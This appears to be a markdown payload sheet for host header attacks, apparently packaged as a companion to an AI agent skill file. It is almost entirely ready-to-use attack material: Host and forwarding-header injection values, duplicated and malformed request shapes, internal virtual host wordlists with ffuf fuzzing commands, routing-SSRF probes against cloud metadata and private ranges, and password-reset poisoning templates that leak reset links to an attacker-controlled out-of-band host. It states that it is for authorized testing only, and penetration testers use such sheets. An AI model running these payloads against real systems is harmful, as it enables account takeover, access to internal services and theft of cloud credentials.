# Host Header Arsenal — `godmode-host-header`

Header sets and wordlists for `SKILL.md`. Authorized testing only. `<oast>` is your Collaborator or interactsh host; add a unique cache buster (`?cb=<random>`) to every request that might be cached.

---

## 1. Host value variants (send one at a time in Burp Repeater)

```text
Host: <oast>
Host: target.example:<oast>                (port field not validated)
Host: target.example:80@<oast>             (userinfo-style parsing in URL builders)
Host: target.example:gm'"<>                (port field reflected unescaped: dangling markup or XSS in emails)
Host: <oast>#target.example                Host: <oast>?target.example      Host: <oast>/target.example
Host: target.example.<oast>                (prefix allow-list: startsWith)
Host: <oast>target.example  / nottarget.example   (suffix allow-list: endsWith without dot anchor)
Host: sub.target.example                   (any subdomain accepted? pair with a subdomain takeover)
Host: TARGET.EXAMPLE    Host: target.example.     (case and trailing dot)
Host: localhost   Host: 127.0.0.1   Host: [::1]   Host: 0   Host: 2130706433   (internal ACL bypass)
Host: 169.254.169.254                      (routing SSRF to cloud metadata; stop at proof)
```

## 2. Override and forwarding headers

```text
X-Forwarded-Host: <oast>
X-Host: <oast>
X-Forwarded-Server: <oast>
X-HTTP-Host-Override: <oast>
X-Original-Host: <oast>
Forwarded: host=<oast>
Forwarded: for=127.0.0.1;host=<oast>;proto=https
X-Forwarded-Host: target.example, <oast>          (list handling: first vs last)
X-Forwarded-Proto: http   X-Forwarded-Port: 1337  X-Forwarded-Scheme: http   (link scheme and port in generated URLs)
```

`X-Forwarded-For`, `X-Real-IP`, `True-Client-IP`, `X-Client-IP` matter for IP-based gating rather than Host; test them together for admin panels that check both. Let Param Miner "Guess headers" find app-specific ones.

## 3. Request-shape variants (raw HTTP/1.1)

```http
GET / HTTP/1.1
Host: target.example
Host: <oast>

GET / HTTP/1.1
Host: <oast>
Host: target.example

GET https://target.example/ HTTP/1.1
Host: <oast>

GET http://<oast>/ HTTP/1.1
Host: target.example

GET / HTTP/1.1
 Host: <oast>
Host: target.example

GET @<oast>/ HTTP/1.1
Host: target.example
```

HTTP/2 (Burp Inspector): set `:authority: target.example` and add a `host: <oast>` header; then swap them.

## 4. Internal virtual host wordlist seeds

```text
localhost  127.0.0.1  admin  administrator  internal  intranet  staging  stage  dev  develop  test  qa  uat
preprod  beta  old  legacy  backup  api-internal  internal-api  admin-api  management  manage  console
dashboard  portal  jenkins  gitlab  grafana  kibana  prometheus  vault  consul  k8s  kubernetes  traefik
<company>-internal  <company>.local  <company>.corp  <app>.svc.cluster.local
```

Grow the list from TLS certificate SANs, JS bundles, error pages and DNS history for the target.

```bash
ffuf -u https://<ip>/ -H 'Host: FUZZ' -w internal-names.txt -ac -mc all -fc 400,421,404
ffuf -u https://<ip>/ -H 'Host: FUZZ.target.example' -w subdomains.txt -ac -mc all
# also over plain HTTP and alternate ports found in the asset inventory
ffuf -u http://<ip>:8080/ -H 'Host: FUZZ.target.example' -w subdomains.txt -ac -mc all
```

## 5. Routing SSRF probes (only within scope)

```text
Host: <oast>                        confirm routing (DNS and HTTP interactions)
Host: 192.168.0.§1§                 Intruder numbers 1-254, compare status and length
Host: 10.0.0.§1§
Host: 172.17.0.§1§                  (Docker default bridge)
Host: kubernetes.default.svc
```

## 6. Reset poisoning request templates

```http
POST /forgot-password HTTP/1.1
Host: target.example
X-Forwarded-Host: <oast>
Content-Type: application/x-www-form-urlencoded

email=you+victim@your-mailbox.test
```

```http
POST /api/auth/forgot HTTP/1.1
Host: target.example:'<a href="//<oast>/?
Content-Type: application/json

{"email":"you+victim@your-mailbox.test"}
```

Check the received email's HTML source (not just the rendered view) for where the injected value landed.
